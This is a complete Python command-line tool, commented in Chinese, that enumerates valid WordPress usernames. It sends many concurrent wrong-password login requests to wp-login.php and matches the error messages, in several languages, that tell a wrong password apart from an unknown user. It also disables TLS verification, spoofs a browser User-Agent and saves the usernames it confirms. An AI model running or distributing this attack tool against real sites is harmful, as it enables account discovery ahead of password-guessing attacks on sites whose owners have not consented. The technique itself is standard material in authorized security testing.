#!/usr/bin/env python3
"""
WordPress 用户名枚举 — 基于登录错误消息差异
原理: WordPress 对"用户不存在"和"密码错误"返回不同的错误消息
  - 用户不存在: "Unknown username" / "Invalid username"
  - 密码错误:   "The password you entered for the username"
"""

import re
import sys
import argparse
import concurrent.futures
import requests
from urllib.parse import urljoin

# 关闭 SSL 警告
requests.packages.urllib3.disable_warnings()

# ── 特征字符串（中英文） ──────────────────────────────────
# WordPress 多语言下的典型错误消息
PASSWORD_ERROR_PATTERNS = [
    r"password you entered",
    r"The password.*is incorrect",
    r"您输入的密码",
    r"密码不正确",
    r"mot de passe.*(?:est |saisi)",           # 法语
    r"contraseña.*(?:es |introducido)",         # 西班牙语
    r"passwort.*(?:ist |eingegeben)",           # 德语
]

USER_NOT_FOUND_PATTERNS = [
    r"Unknown username",
    r"Invalid username",
    r"Invalid email",
    r"用户名未注册",
    r"未知用户名",
    r"identifiant.*(?:invalide|inconnu)",       # 法语
    r"usuario.*(?:no válido|desconocido)",      # 西班牙语
    r"Benutzername.*(?:unbekannt|ungültig)",    # 德语
]

# 已知不存在的随机用户名（负样本锚点）
GHOST_USER = "wp_enum_ghost_nonexist_31415926"


def build_login_url(base_url):
    """构建 /wp-login.php 完整 URL"""
    return urljoin(base_url if base_url.endswith("/") else base_url + "/", "wp-login.php")


def check_user(session, login_url, username, password, timeout):
    """
    发送一次登录请求，返回 (username, exists, error_text)
    """
    data = {
        "log": username,
        "pwd": password,
        "wp-submit": "Log In",
    }

    try:
        r = session.post(
            login_url,
            data=data,
            timeout=timeout,
            allow_redirects=False,
            verify=False,
        )
        text = r.text.lower()
    except requests.RequestException as e:
        return (username, None, str(e))

    # ── 先匹配"密码错误"特征（高置信度 — 用户一定存在） ──
    for pat in PASSWORD_ERROR_PATTERNS:
        if re.search(pat, r.text):
            return (username, True, "密码错误 → 用户存在")

    # ── 再匹配"用户不存在"特征 ──
    for pat in USER_NOT_FOUND_PATTERNS:
        if re.search(pat, r.text):
            return (username, False, "用户不存在")

    # ── 无法判断，返回原始文本片段供人工分析 ──
    # 取 body 中 200 字
    body_match = re.search(r"<body[^>]*>(.*?)</body>", r.text, re.DOTALL)
    snippet = body_match.group(1)[:200] if body_match else r.text[:200]
    snippet = re.sub(r"<[^>]+>", "", snippet).strip()  # 去掉 HTML 标签
    return (username, False, f"无法确定 — {snippet}")


def enumerate_users(base_url, usernames, password="InvalidP@ssw0rd!",
                    threads=10, timeout=15):
    """
    枚举用户名存在性
    base_url  : WordPress 站点 URL
    usernames : 待检测的用户名列表
    password  : 统一使用的错误密码
    threads   : 并发线程数
    timeout   : HTTP 超时 (秒)
    """
    login_url = build_login_url(base_url)
    session = requests.Session()
    session.headers.update({
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                      "AppleWebKit/537.36 (KHTML, like Gecko) "
                      "Chrome/125.0.0.0 Safari/537.36",
    })

    # ── 0. 先 GET 一次 /wp-login.php 获取初始 cookie ──
    print(f"[*] 获取初始 cookie: GET {login_url}")
    try:
        r_init = session.get(login_url, timeout=timeout, verify=False)
        print(f"    状态码 {r_init.status_code}, cookie: "
              f"{dict(session.cookies.get_dict())}")
    except requests.RequestException as e:
        print(f"    [!] GET 失败: {e}")

    # ── 1. 锚点请求：发确定不存在的用户，确认响应特征 ──
    print(f"[*] 发送锚点请求 (用户名: {GHOST_USER}) ...")
    _, _, ghost_err = check_user(session, login_url, GHOST_USER, password, timeout)
    print(f"    锚点响应: {ghost_err}")

    print(f"\n[*] 开始枚举 {len(usernames)} 个用户名 (线程数={threads})\n")

    found = []
    not_found = []
    errors = []

    with concurrent.futures.ThreadPoolExecutor(max_workers=threads) as executor:
        futures = {
            executor.submit(check_user, session, login_url, u, password, timeout): u
            for u in usernames
        }
        for future in concurrent.futures.as_completed(futures):
            username, exists, detail = future.result()
            if exists is None:
                errors.append((username, detail))
                print(f"  [!] {username:30s} 请求失败: {detail}")
            elif exists:
                found.append(username)
                print(f"  [+] {username:30s} 存在  ({detail})")
            else:
                not_found.append(username)
                # 不逐条打印不存在的用户，减少刷屏

    # ── 汇总 ──
    print(f"\n{'='*60}")
    print(f"结果汇总")
    print(f"{'='*60}")
    print(f"存在 ({len(found)}):")
    for u in found:
        print(f"  [+] {u}")
    print(f"\n不存在 ({len(not_found)})")
    print(f"请求失败 ({len(errors)}):")
    for u, e in errors:
        print(f"  [!] {u}: {e}")

    return found, not_found, errors


def load_wordlist(path):
    """加载用户名/密码字典文件"""
    with open(path, "r", encoding="utf-8", errors="ignore") as f:
        return [line.strip() for line in f if line.strip()]


def main():
    parser = argparse.ArgumentParser(
        description="WordPress 用户名枚举 — 登录错误消息差异",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
示例:
  %(prog)s -u http://target.com -U userlist.txt
  %(prog)s -u https://wp.site.com -U admin,editor,test,user
  %(prog)s -u http://192.168.1.1/wordpress -U userlist.txt -t 5 -p 'TestP@ss123'
  %(prog)s -u https://target.com -U names.txt --proxy http://127.0.0.1:8080
        """,
    )
    parser.add_argument("-u", "--url", required=True, help="WordPress 站点 URL")
    parser.add_argument("-U", "--users", required=True,
                        help="用户名列表文件, 或逗号分隔的用户名 'admin,editor'")
    parser.add_argument("-t", "--threads", type=int, default=10, help="并发线程 (默认 10)")
    parser.add_argument("-p", "--password", default="InvalidP@ssw0rd!",
                        help="用于测试的错误密码 (默认 InvalidP@ssw0rd!)")
    parser.add_argument("--timeout", type=int, default=15, help="单个请求超时秒数 (默认 15)")
    parser.add_argument("--proxy", help="HTTP 代理, 例 http://127.0.0.1:8080")
    parser.add_argument("--output", "-o", help="将存在的用户名写入文件")

    args = parser.parse_args()

    # ── 解析用户名列表 ──
    if "," in args.users:
        usernames = [u.strip() for u in args.users.split(",") if u.strip()]
    else:
        usernames = load_wordlist(args.users)

    if not usernames:
        print("[!] 用户名列表为空")
        sys.exit(1)

    # ── 去重 ──
    usernames = list(dict.fromkeys(usernames))
    print(f"[*] 目标: {args.url}")
    print(f"[*] 载入 {len(usernames)} 个待检测用户名")

    found, _, _ = enumerate_users(
        base_url=args.url,
        usernames=usernames,
        password=args.password,
        threads=args.threads,
        timeout=args.timeout,
    )

    # ── 输出到文件 ──
    if args.output and found:
        with open(args.output, "w", encoding="utf-8") as f:
            f.write("\n".join(found))
        print(f"\n[*] 结果已写入: {args.output}")


if __name__ == "__main__":
    main()
